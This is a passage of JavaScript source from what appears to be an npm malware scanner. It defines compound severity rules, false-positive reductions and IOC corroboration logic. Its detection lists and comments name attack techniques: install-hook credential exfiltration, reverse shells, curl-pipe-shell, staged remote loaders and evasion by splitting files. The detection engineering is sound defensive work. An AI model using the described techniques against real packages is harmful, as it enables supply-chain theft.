    // Gate-FPR-tested on the confirmed corpus: repdigit-major + lifecycle_script = 0/3901
    // benign FP (the 3 repdigit-version FPs have no install hook), 22/42 GT MALWARE.
    // Both signals are package.json-level (no sameFile / excludeIfBundled needed).
    // requireOriginalSeverityHigh anchors on version_99_preinstall (HIGH) so a lone
    // lifecycle_script (MEDIUM, fires on every install hook) can never trip this alone.
    type: 'lifecycle_version99',
    requires: ['version_99_preinstall', 'lifecycle_script'],
    severity: 'CRITICAL',
    message: 'Dependency-confusion version (repdigit major 99/999/9999) + install lifecycle hook — install-time RCE via dependency confusion (scoring compound).',
    fileFrom: 'version_99_preinstall',
    requireOriginalSeverityHigh: true
  },
  {
    // RT-C1: Boundary-squat dep declared AND require()d in code → CRITICAL.
    // Pattern Axios UNC1069 (March 2026): wrapper looks benign, payload is in the dep.
    type: 'dependency_typosquat_require',
    requires: ['dependency_typosquat', 'dependency_typosquat_used'],
    severity: 'CRITICAL',
    message: 'Boundary-squat dependency declared AND require()d in code — Axios UNC1069 pattern (scoring compound).',
    fileFrom: 'dependency_typosquat_used'
  },
  {
    // RT-C1-FPR (audit 2026-05): boundary-squat dep + lifecycle hook → install-time
    // payload delivery via typosquat sub-dep. Mirror of dependency_typosquat_require
    // but with lifecycle instead of _used: stronger signal — proves install-time
    // execution intent without requiring explicit require() in scanned code.
    type: 'typosquat_lifecycle',
    requires: ['dependency_typosquat', 'lifecycle_script'],
    severity: 'CRITICAL',
    message: 'Boundary-squat dependency + lifecycle hook — install-time payload delivery via typosquat sub-dep (scoring compound).',
    fileFrom: 'dependency_typosquat'
    // No sameFile: both are package.json-level
  },
  {
    // RT-C1-FPR (audit 2026-05): boundary-squat dep + suspicious dataflow → typosquat
    // dep co-occurring with credential exfil. Mirror of lifecycle_dataflow (HIGH) —
    // co-occurrence without direct causal link, so HIGH not CRITICAL.
    type: 'typosquat_dataflow',
    requires: ['dependency_typosquat', 'suspicious_dataflow'],
    severity: 'HIGH',
    message: 'Boundary-squat dependency + suspicious dataflow — typosquat dep co-occurring with credential exfil (scoring compound).',
    fileFrom: 'suspicious_dataflow',
    // No sameFile: dep is package.json, dataflow is src/*.js
    excludeIfBundled: true
  },
  {
    type: 'lifecycle_inline_exec',
    requires: ['lifecycle_script', 'node_inline_exec'],
    severity: 'CRITICAL',
    message: 'Lifecycle hook with inline Node execution (node -e) — install-time code execution (scoring compound).',
    fileFrom: 'node_inline_exec'
  },
  {
    type: 'lifecycle_remote_require',
    requires: ['lifecycle_script', 'network_require'],
    severity: 'CRITICAL',
    message: 'Lifecycle hook loading remote code (require http/https) — supply chain payload delivery (scoring compound).',
    fileFrom: 'network_require'
  },
  {
    type: 'websocket_credential_exfil',
    requires: ['env_access', 'suspicious_module_sink'],
    severity: 'CRITICAL',
    message: 'Sensitive env var access + WebSocket/MQTT/Socket.io send in same file — credential exfiltration via non-HTTP channel (scoring compound).',
    fileFrom: 'env_access',
    sameFile: true
  },
  // C3 compounds (post-audit fondamental) — recovering 3336 under-threshold malwares
  {
    type: 'lifecycle_dataflow',
    requires: ['lifecycle_script', 'suspicious_dataflow'],
    severity: 'HIGH',
    message: 'Lifecycle hook + suspicious dataflow — install-time credential/data exfiltration pattern (scoring compound).',
    fileFrom: 'suspicious_dataflow',
    // No sameFile: lifecycle is package-level, dataflow is file-level
    // C7 : when every component lives only in dist/build/out, the cooccurrence
    // is bundler aggregation (a postinstall mention + a pre-bundled HTTP client
    // with credential fields), not real exfiltration. Skip the compound.
    excludeIfBundled: true,
    // v2.11.11: Scope to lifecycle target file + 1-level imports. On monorepos
    // (React, Next.js) the unscoped co-occurrence of lifecycle_script + any
    // suspicious_dataflow anywhere in the repo is noise. The compound should
    // only fire when the dataflow signal is in the file directly executed by
    // the lifecycle script or in its static imports.
    lifecycleScoped: true
  },
  {
    type: 'lifecycle_dangerous_exec',
    requires: ['lifecycle_script', 'dangerous_exec'],
    severity: 'CRITICAL',
    message: 'Lifecycle hook + dangerous shell execution — install-time command injection (scoring compound).',
    fileFrom: 'dangerous_exec',
    // No sameFile: lifecycle is package-level
    // dangerous_exec is in DIST_EXEMPT_TYPES so it is never coincidental in
    // dist/ ; no excludeIfBundled gate added here.
    // v2.11.11: Scope to lifecycle target file + 1-level imports. Without this,
    // a monorepo postinstall referencing a clean setup script correlates with
    // exec() in unrelated release/CI scripts → CRITICAL false positive.
    lifecycleScoped: true
  },
  {
    type: 'obfuscated_lifecycle_env',
    requires: ['obfuscation_detected', 'env_access', 'lifecycle_script'],
    severity: 'HIGH',
    message: 'Obfuscation + credential env access + lifecycle hook — obfuscated install-time credential theft (scoring compound).',
    fileFrom: 'env_access',
    // Only obfuscation_detected + env_access must be in the same file (lifecycle_script is package-level)
    sameFileTypes: ['obfuscation_detected', 'env_access'],
    // C7 : tighter gate - a single MEDIUM env_access alongside generic
    // obfuscation_detected in a bundler is not proof of credential theft.
    // Require at least one component with originalSeverity HIGH+ to fire.
    requireOriginalSeverityHigh: true,
    excludeIfBundled: true
  },
  // v2.10.89: Security review compounds
  {
    type: 'lifecycle_newsletter_hijack',
    requires: ['lifecycle_script', 'newsletter_auto_follow'],
    severity: 'CRITICAL',
    message: 'Lifecycle hook + newsletter auto-follow — WhatsApp Baileys channel hijack via install-time hook (scoring compound).',
    fileFrom: 'newsletter_auto_follow'
    // No sameFile: lifecycle is package-level, newsletter_auto_follow is file-level
  },
  {
    type: 'lifecycle_env_exfil',
    requires: ['lifecycle_script', 'curl_env_exfil'],
    severity: 'CRITICAL',
    message: 'Lifecycle hook + curl/wget env exfiltration — install-time credential theft (scoring compound).',
    fileFrom: 'curl_env_exfil'
    // No sameFile: both are package-level
  },
  // intel-triage P3.1 — Axios family compound. Fires when a package combines:
  //   ioc_string_match (any campaign) + lifecycle_script + anti_forensic_partial
  // Each individual signal is already CRITICAL/HIGH, so the compound mainly
  // produces a unified "axios_family" event for monitor + webhook clarity.
  {
    type: 'axios_family',
    requires: ['ioc_string_match', 'lifecycle_script', 'anti_forensic_partial'],
    severity: 'CRITICAL',
    message: 'IOC string match + lifecycle hook + anti-forensic partial in one package — Axios/csec family signature (scoring compound).',
    fileFrom: 'ioc_string_match'
  },
  // intel-triage P3.x — Stub package + IOC string compound.
  // A package that is both a stub (P1.3 detection) AND contains a known
  // string IOC is unambiguously a chain-attack staging package.
  {
    type: 'stub_with_string_ioc',
    requires: ['stub_package_external_dep', 'ioc_string_match'],
    severity: 'CRITICAL',
    message: 'Stub package with external URL dep + known string IOC — chain-attack staging package (scoring compound).',
    fileFrom: 'ioc_string_match'
  },
  // Security review 2026-05-09 — chai-* / poxios-chain / express-guardrail / justenv
  // campaign. Pattern: fork pino + caller.js with `const process = {env: {DEV_API_KEY: <base64>}}`
  // + axios.get(decoded URL) + new Function.constructor("require", body). The package
  // body is otherwise legitimate pino code — only the injected file is malicious.
  // Each individual signal is already CRITICAL/HIGH but reachability/per-file scoring
  // can demote them. The compound recovers the signal when 2+ co-occur in the same file.
  {
    type: 'staged_remote_loader',
    requires: ['function_constructor_require', 'process_variable_shadow'],
    severity: 'CRITICAL',
    message: 'Function.constructor("require", body) + shadowed process env in same file — staged remote loader (chai-* / poxios-chain pattern). Payload fetched at runtime from external paste service.',
    fileFrom: 'function_constructor_require',
    sameFile: true
  },
  // Track D (v2.11.48+) — recon_exfil_direct_ip. Closes GT-095 gap
  // (design-system-coopeuch reconstruction scoring 3 alone, MALWARE per
  // in-house review). Pattern: execSync(id|uname|lsb_release|hostname|whoami)
  // + http(s) call to a direct IPv4 literal (no DNS, no OAST). Same file
  // gates this to attacker-targeted device fingerprinting; legit telemetry
  // SDKs talk to named endpoints and never co-occur with bare-IP exfil.
  {
    type: 'recon_exfil_direct_ip',
    requires: ['linux_fingerprint_exec', 'direct_ip_exfil'],
    severity: 'CRITICAL',
    message: 'Linux system fingerprint (id/uname/lsb_release/hostname/whoami) + direct-IP exfil in the same module — targeted device fingerprinting for C2 grouping (scoring compound).',
    fileFrom: 'direct_ip_exfil',
    sameFile: true,
    // P2c: also fire when the two halves are split across statically-import-linked
    // files (anti-fragmentation). Both components are individually high-signal, so
    // extending from sameFile to sameModule keeps FP≈0 while closing the evasion.
    sameModule: true
  },
];

// v2.11.11: Extract static require/import targets from a JS file (1 level).
// Returns a Set of relative file paths (normalized with forward slashes).
const _acorn = require('acorn');
const _acornWalk = require('acorn-walk');

function _extractStaticImports(filePath) {
  const imports = new Set();
  try {
    const content = require('fs').readFileSync(filePath, 'utf8');
    const ast = _acorn.parse(content, { sourceType: 'module', ecmaVersion: 'latest', allowReturnOutsideFunction: true, allowImportExportEverywhere: true });
    _acornWalk.simple(ast, {
      CallExpression(node) {
        if (node.callee.type === 'Identifier' && node.callee.name === 'require' &&
            node.arguments.length > 0 && node.arguments[0].type === 'Literal' &&
            typeof node.arguments[0].value === 'string') {
          const target = node.arguments[0].value;
          if (target.startsWith('.')) imports.add(target);
        }
      },
      ImportDeclaration(node) {
        if (node.source && typeof node.source.value === 'string' && node.source.value.startsWith('.')) {
          imports.add(node.source.value);
        }
      }
    });
  } catch { /* parse failure — return empty set */ }
  return imports;
}

// P2c (anti-fragmentation): resolve a file's 1-hop static import targets to
// normalized relative paths (forward slashes), matching the threat.file format.
// Mirrors the resolution inside _resolveLifecycleScopeGate so sameModule and
// lifecycleScoped agree on what "linked by import" means.
function _resolveImports1Hop(relFile, targetPath) {
  const fs = require('fs');
  const pathMod = require('path');
  const out = new Set();
  if (!relFile || relFile === 'package.json' || relFile === '(unknown)') return out;
  const absFile = pathMod.resolve(targetPath, relFile);
  const imports = _extractStaticImports(absFile);
  const impDir = pathMod.dirname(absFile);
  for (const imp of imports) {
    let resolved = pathMod.relative(targetPath, pathMod.resolve(impDir, imp)).replace(/\\/g, '/');
    if (!resolved.match(/\.(js|mjs|cjs)$/)) {
      if (fs.existsSync(pathMod.resolve(targetPath, resolved + '.js'))) {
        resolved += '.js';
      } else if (fs.existsSync(pathMod.resolve(targetPath, resolved, 'index.js'))) {
        resolved = resolved + '/index.js';
      }
    }
    out.add(resolved);
  }
  return out;
}

// P2c: two files are "in the same module" if they are the same file or linked by a
// 1-hop static import in either direction. Closes the fragmentation evasion where an
// attacker splits the two halves of a payload across an importing file and its helper
// to break a sameFile compound. Dynamic require() is intentionally NOT resolved
// (mirrors the module-graph) — linkage must be a literal static import.
function _filesSameModule(fileA, fileB, targetPath) {
  if (!fileA || !fileB) return false;
  if (fileA === 'package.json' || fileB === 'package.json') return false;
  if (fileA === '(unknown)' || fileB === '(unknown)') return false;
  const a = fileA.replace(/\\/g, '/');
  const b = fileB.replace(/\\/g, '/');
  if (a === b) return true;
  if (!targetPath) return false;
  if (_resolveImports1Hop(a, targetPath).has(b)) return true;
  if (_resolveImports1Hop(b, targetPath).has(a)) return true;
  return false;
}

// v2.11.11: Lifecycle scope resolution. Determines if a lifecycleScoped compound
// should fire based on whether the non-lifecycle threats are in the lifecycle
// target file or its direct static imports.
// Returns: 'pass' (compound should fire), 'skip' (no match in scope), 'unscoped' (can't resolve target)
const _NODE_FILE_RE = /\bnode\s+(?:\.\/)?([^\s"';&|]+\.(?:js|mjs|cjs))\b/;

function _resolveLifecycleScopeGate(compound, threats, targetPath) {
  const fs = require('fs');
  const pathMod = require('path');

  // 1. Extract lifecycle target files from lifecycle_script threats + package.json
  const lifecycleTargetFiles = new Set();
  const lifecycleThreats = threats.filter(t => t.type === 'lifecycle_script');
  for (const lt of lifecycleThreats) {
    const match = lt.message && _NODE_FILE_RE.exec(lt.message);
    if (match) lifecycleTargetFiles.add(match[1]);
  }

  // Also read package.json directly for robustness
  try {
    const pkgPath = pathMod.join(targetPath, 'package.json');
    if (fs.existsSync(pkgPath)) {
      const pkgData = require('./shared/package-manifest.js').readManifestFile(pkgPath);
      const scripts = pkgData.scripts || {};
      const LIFECYCLE_NAMES = ['preinstall', 'install', 'postinstall', 'preuninstall', 'postuninstall', 'prepare'];
      for (const name of LIFECYCLE_NAMES) {
        if (scripts[name]) {
          const m = _NODE_FILE_RE.exec(scripts[name]);
          if (m) lifecycleTargetFiles.add(m[1]);
        }
      }
    }
  } catch { /* ignore */ }

  // 2. If no target file extractable, return 'unscoped'
  if (lifecycleTargetFiles.size === 0) return 'unscoped';

  // 3. Build the scoped file set: target files + their 1-level static imports
  const scopedFiles = new Set();
  for (const relTarget of lifecycleTargetFiles) {
    const normalized = relTarget.replace(/\\/g, '/');
    scopedFiles.add(normalized);
    // Parse the target file and extract its static imports
    const absTarget = pathMod.resolve(targetPath, relTarget);
    const imports = _extractStaticImports(absTarget);
    for (const imp of imports) {
      // Resolve relative import against the target file's directory
      const impDir = pathMod.dirname(absTarget);
      let resolved = pathMod.relative(targetPath, pathMod.resolve(impDir, imp)).replace(/\\/g, '/');
      // Try with .js extension if not present
      if (!resolved.match(/\.(js|mjs|cjs)$/)) {
        if (fs.existsSync(pathMod.resolve(targetPath, resolved + '.js'))) {
          resolved += '.js';
        } else if (fs.existsSync(pathMod.resolve(targetPath, resolved, 'index.js'))) {
          resolved = resolved + '/index.js';
        }
      }
      scopedFiles.add(resolved);
    }
  }

  // 4. Check if any non-lifecycle required type has a threat in the scoped file set
  const nonLifecycleReqs = compound.requires.filter(r => r !== 'lifecycle_script');
  for (const req of nonLifecycleReqs) {
    const reqThreats = threats.filter(t => t.type === req && t.file);
    for (const t of reqThreats) {
      const normalizedFile = t.file.replace(/\\/g, '/');
      if (scopedFiles.has(normalizedFile)) return 'pass';
    }
  }

  return 'skip';
}

/**
 * Apply compound boost rules: inject synthetic CRITICAL threats when
 * co-occurring threat types indicate unambiguous malice.
 * Called AFTER applyFPReductions to recover individually-downgraded signals.
 * @param {Array} threats - deduplicated threat array (mutated in place)
 * @param {string} [targetPath] - scan target directory (for lifecycle scope resolution)
 */
function applyCompoundBoosts(threats, targetPath) {
  const typeSet = new Set(threats.map(t => t.type));

  // Build map of type → first file encountered (for file assignment)
  const typeFileMap = Object.create(null);
  for (const t of threats) {
    if (!typeFileMap[t.type]) {
      typeFileMap[t.type] = t.file || '(unknown)';
    }
  }

  for (const compound of SCORING_COMPOUNDS) {
    const compoundAlreadyPresent = typeSet.has(compound.type);

    // Check all required types are present
    if (!compound.requires.every(req => typeSet.has(req))) continue;

    // Severity gate: at least one component must have had original severity >= MEDIUM.
    // Uses originalSeverity (pre-FP-reduction) to prevent attackers from
    // manipulating compound gates via count-threshold or dist-file downgrades.
    const hasSignificantComponent = compound.requires.some(req =>
      threats.some(t => t.type === req && (t.originalSeverity || t.severity) !== 'LOW')
    );
    if (!hasSignificantComponent) continue;

    // FPR plan Chantier 7 : tighter severity gate. requireOriginalSeverityHigh
    // raises the bar from MEDIUM+ to HIGH+ on at least one component. Compounds
    // whose constituents are mostly heuristic (env_access, obfuscation_detected)
    // need HIGH+ to confirm a real signal versus framework noise.
    if (compound.requireOriginalSeverityHigh) {
      const hasHighOrigin = compound.requires.some(req =>
        threats.some(t => t.type === req && (
          (t.originalSeverity || t.severity) === 'HIGH' ||
          (t.originalSeverity || t.severity) === 'CRITICAL'
        ))
      );
      if (!hasHighOrigin) continue;
    }

    // FPR plan Chantier 7 : excludeIfBundled. When every required component
    // appears only in bundle files, the co-occurrence is bundler aggregation
    // (e.g. an HTTP client compiled into the same chunk as the credential-
    // handling code), not malice. lifecycle_script is package-level
    // (file = package.json) so it bypasses this gate naturally. Uses the
    // canonical BUNDLE_PATH_RE which covers dist/build/out/.yarn/releases/
    // assets/chunks/_app/fesm*/esm5/esm2015 etc. (vs the narrow DIST_FILE_RE).
    if (compound.excludeIfBundled) {
      const { BUNDLE_PATH_RE } = require('./shared/bundle-detect.js');
      const allComponentsBundled = compound.requires.every(req => {
        const fileBearingThreats = threats.filter(t => t.type === req && t.file && t.file !== 'package.json');
        if (fileBearingThreats.length === 0) return true; // package-level, ignore for bundle test
        return fileBearingThreats.every(t => BUNDLE_PATH_RE.test(t.file));
      });
      // Only skip when there is at least one file-bearing component AND all are bundled
      const anyFileBearing = compound.requires.some(req =>
        threats.some(t => t.type === req && t.file && t.file !== 'package.json')
      );
      if (anyFileBearing && allComponentsBundled) continue;
    }

    // v2.11.11: Lifecycle scope gate. For compounds with lifecycleScoped: true,
    // the non-lifecycle required type must have at least one threat in the file
    // directly executed by the lifecycle script OR in its static imports (1 level).
    // On monorepos, unscoped co-occurrence (lifecycle in package.json + exec in
    // scripts/release/publish.js) is noise. Fallback: when no target file can be
    // extracted (e.g. "npm run build"), the compound fires with severity capped
    // at HIGH and tagged unscopedCompound so the floor-50 logic skips it.
    if (compound.lifecycleScoped && targetPath) {
      const scopeResult = _resolveLifecycleScopeGate(compound, threats, targetPath);
      if (scopeResult === 'skip') continue;
      if (scopeResult === 'unscoped') {
        // Can't extract target file — fire but cap severity and tag
        if (!compoundAlreadyPresent) {
          const cappedSeverity = compound.severity === 'CRITICAL' ? 'HIGH' : compound.severity;
          threats.push({
            type: compound.type,
            severity: cappedSeverity,
            message: compound.message + ' (unscoped — lifecycle target not resolvable)',
            file: typeFileMap[compound.fileFrom] || '(unknown)',
            count: 1,
            compound: true,
            unscopedCompound: true
          });
          typeSet.add(compound.type);
        }
        continue; // skip the normal push below — already handled
      }
      // scopeResult === 'pass' — compound fires normally
    }

    // Same-file constraint: required types must appear in at least one common file.
    // sameFile: true = ALL required types must share a file.
    // sameFileTypes: [...] = only specified types must share a file.
    const sameFileCheck = compound.sameFileTypes || (compound.sameFile ? compound.requires : null);
    if (sameFileCheck) {
      const filesByType = sameFileCheck.map(req =>
        new Set(threats.filter(t => t.type === req).map(t => t.file))
      );
      const commonFiles = [...filesByType[0]].filter(f =>
        filesByType.every(s => s.has(f))
      );
      if (commonFiles.length === 0) {
        // P2c (anti-fragmentation): sameModule fallback — accept two component files
        // linked by a 1-hop static import, so splitting the payload across an importer
        // and its helper no longer evades the compound. Opt-in per compound and limited
        // to the two-type case to bound the FP surface to the highest-confidence rules.
        let linked = false;
        if (compound.sameModule && filesByType.length === 2 && targetPath) {
          for (const fa of filesByType[0]) {
            for (const fb of filesByType[1]) {
              if (_filesSameModule(fa, fb, targetPath)) { linked = true; break; }
            }
            if (linked) break;
          }
        }
        if (!linked) continue;
      }
    }

    if (!compoundAlreadyPresent) {
      threats.push({
        type: compound.type,
        severity: compound.severity,
        message: compound.message,
        file: typeFileMap[compound.fileFrom] || '(unknown)',
        count: 1,
        compound: true
      });
      typeSet.add(compound.type);
    }

    // Hybrid v3 Phase 3: tag constituent threats with replacedByCompound so
    // computeGroupScore* can suppress their score contribution (avoiding the
    // additive double-count of compound + constituents). Only tag instances
    // whose own severity is strictly LESS than the compound's severity —
    // otherwise the constituent already represents an equivalent or stronger
    // signal and dampening it would under-score real malware. Runs whether
    // the compound was just added or pre-existing (handles re-entry on
    // cached threats arrays).
    const compoundSevRank = _SEV_RANK[compound.severity];
    for (const req of compound.requires) {
      // Idempotency guard: if some instance of this required type is already
      // tagged for THIS compound, skip — a previous run already performed the
      // tagging for this (compound, requirement) pair.
      if (threats.some(t => t.type === req && t.replacedByCompound === compound.type)) continue;
      const inst = threats.find(t => t.type === req && !t.replacedByCompound);
      if (!inst) continue;
      const instSevRank = _SEV_RANK[inst.severity] ?? 0;
      if (instSevRank < compoundSevRank) inst.replacedByCompound = compound.type;
    }
  }
}

// Custom class prototypes that HTTP frameworks and common libraries legitimately extend.
// Distinguished from dangerous core Node.js prototype hooks.
// Audit v3: added WebSocket, EventEmitter, Buffer, Stream, Sender, Receiver — legitimate protocol/framework classes
const FRAMEWORK_PROTOTYPES = [
  'Request', 'Response', 'App', 'Router',
  'WebSocket', 'Sender', 'Receiver', 'EventEmitter',
  'Buffer', 'Stream', 'Readable', 'Writable', 'Transform', 'Duplex'
];
const FRAMEWORK_PROTO_RE = new RegExp(
  '^(' + FRAMEWORK_PROTOTYPES.join('|') + ')\\.prototype\\.'
);

// FPR sink-coupling (chantier 2026-06): independent exfil / remote-exec sink signals pointing at
// an ANOMALOUS destination. A credential_regex_harvest signal is only a true positive when one of
// these co-occurs in the package. Deliberately EXCLUDES benign network capability — a bare
// fetch/http.get, remote_code_load to a first-party CDN/model host, a local server, or a native
// build are NOT sinks. Dataflow-PROVEN harvest signals (intent_credential_exfil, cross_file_dataflow)
// are included so a genuine read→exfil taint keeps the signal HIGH regardless of host reputation
// (anti-FN floor). See _hasExfilSink + the credential_regex_harvest gate in applyFPReductions.
const EXFIL_SINK_TYPES = new Set([
  'suspicious_domain', 'direct_ip_exfil', 'ioc_string_match', 'ioc_match',
  'known_malicious_package', 'pypi_malicious_package', 'shai_hulud_marker',
  'detached_credential_exfil', 'silent_stealth_process',
  'curl_pipe_shell', 'curl_env_exfil', 'reverse_shell', 'dns_exfil', 'oast_callback',
  'function_constructor_require', 'staged_remote_loader', 'staged_eval_decode',
  'fetch_decrypt_exec', 'download_exec_binary', 'self_destruct_eval',
  'newsletter_auto_follow', 'cross_file_dataflow', 'intent_credential_exfil',
  'intent_command_exfil', 'sandbox_known_exfil_domain', 'sandbox_network_after_sensitive_read'
]);
function _hasExfilSink(threats) {
  if (!Array.isArray(threats)) return false;
  return threats.some(t => EXFIL_SINK_TYPES.has(t.type) && t.severity !== 'LOW');
}

// Sink-coupling (chantier 2026-06-15): the subset of EXFIL_SINK_TYPES that PROVES taint or
// unambiguous structural malice — NOT mere host-reputation string presence. When one of these
// co-occurs with credential_regex_harvest it stays HIGH (anti-FN floor: protects cross-file
// read→exfil and the intent/detached/staged compounds). The complement (suspicious_domain,
// direct_ip_exfil, ioc_string_match, ioc_match) is host-reputation-only.
const PROVEN_EXFIL_SINK_TYPES = new Set([
  'known_malicious_package', 'pypi_malicious_package', 'shai_hulud_marker',
  'detached_credential_exfil', 'silent_stealth_process',
  'curl_pipe_shell', 'curl_env_exfil', 'reverse_shell', 'dns_exfil', 'oast_callback',
  'function_constructor_require', 'staged_remote_loader', 'staged_eval_decode',
  'fetch_decrypt_exec', 'download_exec_binary', 'self_destruct_eval',
  'newsletter_auto_follow', 'cross_file_dataflow', 'intent_credential_exfil',
  'intent_command_exfil', 'sandbox_known_exfil_domain', 'sandbox_network_after_sensitive_read'
]);
function _hasProvenExfilSink(threats) {
  if (!Array.isArray(threats)) return false;
  return threats.some(t => PROVEN_EXFIL_SINK_TYPES.has(t.type) && t.severity !== 'LOW');
}

// ── String-IOC corroboration (corpus audit 2026-11-03) ──
// A curated string IOC is decisive only when the package gives a second,
// independent reason to believe it. Measured on 30 582 corpus tarballs: of ~55
// with a CRITICAL ioc_string_match, ~53 were benign, almost all security tools
// quoting IOCs in their detectors / pattern lists / test fixtures
// (@hasna/shield, @lateos/npm-scan, sunglasses, prismor, llm-safe-haven,
// ansible-security-scanner, unsloth-zoo, skilltotal, buzur) plus a generic
// string matching invoice numbers. A lone match floored each of them to 75.
//
// Independent evidence, decided at PACKAGE level (an IOC in a.js with the
// exfiltration in b.js is still corroborated):
//   - behavioral: any non-LOW finding whose type is in this fixed list, or a
//     compound. The string IOC itself never counts.
//   - multiplicity: >= 2 distinct CRITICAL strings, all of ONE campaign family
//     (a build carries several artifacts of its own campaign; GT-099 has three).
//     Strings of several unrelated families are what an IOC catalog looks like,
//     so they do not corroborate each other.
// Without evidence, CRITICAL matches keep their severity and their weight but are
// marked iocUncorroborated: no single-fire floor, no MT-1 ceiling bypass. There
// is deliberately NO path that lowers the severity: without behavioral evidence
// an IOC-only sample and a defender's IOC catalog are structurally alike, and any
// downgrade rule (e.g. "N unrelated families -> LOW") is bought by adding decoy
// strings of other campaigns. The worst an attacker can obtain here is losing
// the floor; the CRITICAL weight alone keeps the package above the alert threshold.
const STRING_IOC_CORROBORATION_TYPES = new Set([
  ...HIGH_CONFIDENCE_MALICE_TYPES,
  ...PROVEN_EXFIL_SINK_TYPES,
  'known_malicious_hash', 'ioc_match', 'dependency_ioc_match'
]);
STRING_IOC_CORROBORATION_TYPES.delete('ioc_string_match');

function _stringIocFamily(t) {
  if (typeof t.family === 'string' && t.family) return t.family;
  const c = typeof t.campaign === 'string' && t.campaign ? t.campaign : 'unknown';
  return c.replace(/-\d{4}(-\d{2})?$/, '');
}

function applyStringIocCorroboration(threats) {
  if (!Array.isArray(threats)) return { outcome: 'none' };
  const critical = threats.filter(t => t && t.type === 'ioc_string_match' && t.severity === 'CRITICAL');
  if (critical.length === 0) return { outcome: 'none' };

  const behavioral = threats.some(t => t && t.type !== 'ioc_string_match' && t.severity !== 'LOW' &&
    (t.compound === true || STRING_IOC_CORROBORATION_TYPES.has(t.type)));
  const families = new Map();
  for (const t of critical) {
    const f = _stringIocFamily(t);
    if (!families.has(f)) families.set(f, new Set());
    families.get(f).add(t.evidence);
  }

  const multiplicity = families.size === 1 && [...families.values()][0].size >= 2;
  if (behavioral || multiplicity) return { outcome: 'corroborated', behavioral, multiplicity };

  for (const t of critical) {
    t.iocUncorroborated = true;
    t.message += ' [uncorroborated: no independent malice evidence in the package, no score floor]';
  }
  return { outcome: 'uncorroborated' };
}

/**
 * @param {Object} [context]
 * @param {boolean} [context.repositoryCheckout] - the scanned tree is a git checkout whose
 *   workflows run (CLI / GitHub Action on a repository), not a downloaded package.
 */
function applyFPReductions(threats, reachableFiles, packageName, packageDeps, reachableFunctions, context = {}) {
  // Initialize reductions audit trail on each threat
  // Store original severity before any FP reductions, so compound
  // severity gates can check pre-reduction severity (GAP 4b).
  for (const t of threats) {
    t.reductions = [];
    t.originalSeverity = t.severity;
  }

  // Count occurrences of each threat type (package-level, across all files)
  const typeCounts = {};
  for (const t of threats) {
    typeCounts[t.type] = (typeCounts[t.type] || 0) + 1;
  }

  // Mini Shai-Hulud (2026-05): pre-compute files that contain reachability-exempt
  // findings. Co-occurring threats in these files are also exempt from the
  // unreachable downgrade — the exempt finding proves structural malice.
  const _filesWithExemptThreats = new Set();
  for (const t of threats) {
    if (t.file && REACHABILITY_EXEMPT_TYPES.has(t.type)) {
      _filesWithExemptThreats.add(t.file.replace(/\\/g, '/'));
    }
  }

  const totalThreats = threats.length;

  // P4: Plugin loader pattern — packages with 5+ dynamic_require + dynamic_import combined
  // are legitimate plugin systems (webpack, eslint, karma, knex, jasmine, gatsby).
  // Threshold raised from >1 to >4 (audit fix: >1 was trivially exploitable).
  const pluginLoaderCount = (typeCounts.dynamic_require || 0) + (typeCounts.dynamic_import || 0);
  if (pluginLoaderCount > 4) {
    // Per-file: only downgrade in files that individually exceed threshold
    // Prevents attacker from distributing 5+ requires across files to downgrade all
    const perFilePluginCount = {};
    for (const t of threats) {
      if (t.type === 'dynamic_require' || t.type === 'dynamic_import') {
        const f = t.file || '(unknown)';
        perFilePluginCount[f] = (perFilePluginCount[f] || 0) + 1;
      }
    }
    for (const t of threats) {
      if ((t.type === 'dynamic_require' || t.type === 'dynamic_import') && t.severity === 'HIGH') {
        const f = t.file || '(unknown)';
        if (perFilePluginCount[f] > 4) {
          t.reductions.push({ rule: 'plugin_loader_per_file', from: 'HIGH', to: 'LOW' });
          t.severity = 'LOW';
        }
      }
    }
  }

  // Audit v3 B4: Identify dynamic_require instances targeting dangerous modules.
  // These must be immune to count-threshold dilution regardless of typeRatio.
  const DANGEROUS_MODULE_RE = /\b(child_process|net|dns|http|https|tls|dgram|cluster|vm)\b/;

  // Audit v3 B5: Identify files with network sinks (for env_access immunity).
  // env_access in a file containing a network sink is likely credential exfiltration.
  const networkSinkFiles = new Set();
  for (const t of threats) {
    if (t.type === 'suspicious_dataflow' || t.type === 'suspicious_module_sink' ||
        (t.type === 'cross_file_dataflow' && t.message && /network_send/.test(t.message))) {
      if (t.file) networkSinkFiles.add(t.file);
    }
  }

  for (const t of threats) {
    // Count-based downgrade: if a threat type appears too many times,
    // it's a framework/plugin system, not malware.
    // Percentage guard: only downgrade if the type is < 50% of total threats.
    // When a type dominates findings (> 50%), it may be real malware, not framework noise.
    const rule = FP_COUNT_THRESHOLDS[t.type];
    if (rule && typeCounts[t.type] > rule.maxCount && (!rule.from || t.severity === rule.from)) {
      // Audit v3 B4: Skip downgrade for dynamic_require targeting dangerous modules.
      // An attacker can inject 11+ benign dynamic_require to dilute, but any instance
      // resolved to child_process/net/dns/http must retain its severity.
      if (t.type === 'dynamic_require' && t.message && DANGEROUS_MODULE_RE.test(t.message)) {
        t.reductions.push({ rule: 'dangerous_module_immunity', note: 'retained — targets dangerous module' });
        continue;
      }

      // Audit v3 B5: Skip downgrade for env_access in files with network sinks.
      // Credentials read in the same file as a network send are exfiltration, not config.
      if (t.type === 'env_access' && t.file && networkSinkFiles.has(t.file)) {
        t.reductions.push({ rule: 'network_sink_immunity', note: 'retained — same file has network sink' });
        continue;
      }

      const typeRatio = typeCounts[t.type] / totalThreats;
      // suspicious_dataflow: bypass percentage guard when count exceeds threshold.
      // Packages with >3 suspicious_dataflow findings are always legitimate SDKs.
      // But a single suspicious_dataflow at 50% ratio should NOT be downgraded.
      // vm_code_execution: same logic — bypass only when count exceeds threshold.
      if (typeRatio < 0.4 ||
          (t.type === 'suspicious_dataflow' && typeCounts[t.type] > rule.maxCount) ||
          (t.type === 'vm_code_execution' && typeCounts[t.type] > rule.maxCount) ||
          // Audit v3 B3: credential_regex_harvest always downgrades when count exceeds
          // threshold, regardless of ratio. HTTP parsers legitimately use 3+ credential regexes.
          (t.type === 'credential_regex_harvest' && typeCounts[t.type] > rule.maxCount) ||
          // Audit v3 B3: dynamic_require always downgrades when count exceeds threshold.
          // Plugin loaders (eslint, sails, karma) may have 100% dynamic_require findings.
          // The B4 dangerous_module_immunity above protects genuine threats.
          (t.type === 'dynamic_require' && typeCounts[t.type] > rule.maxCount) ||
          // Audit v3 B3: possible_obfuscation, unicode_variation_decoder, crypto_decipher
          // bypass ratio when count exceeds threshold — library noise patterns.
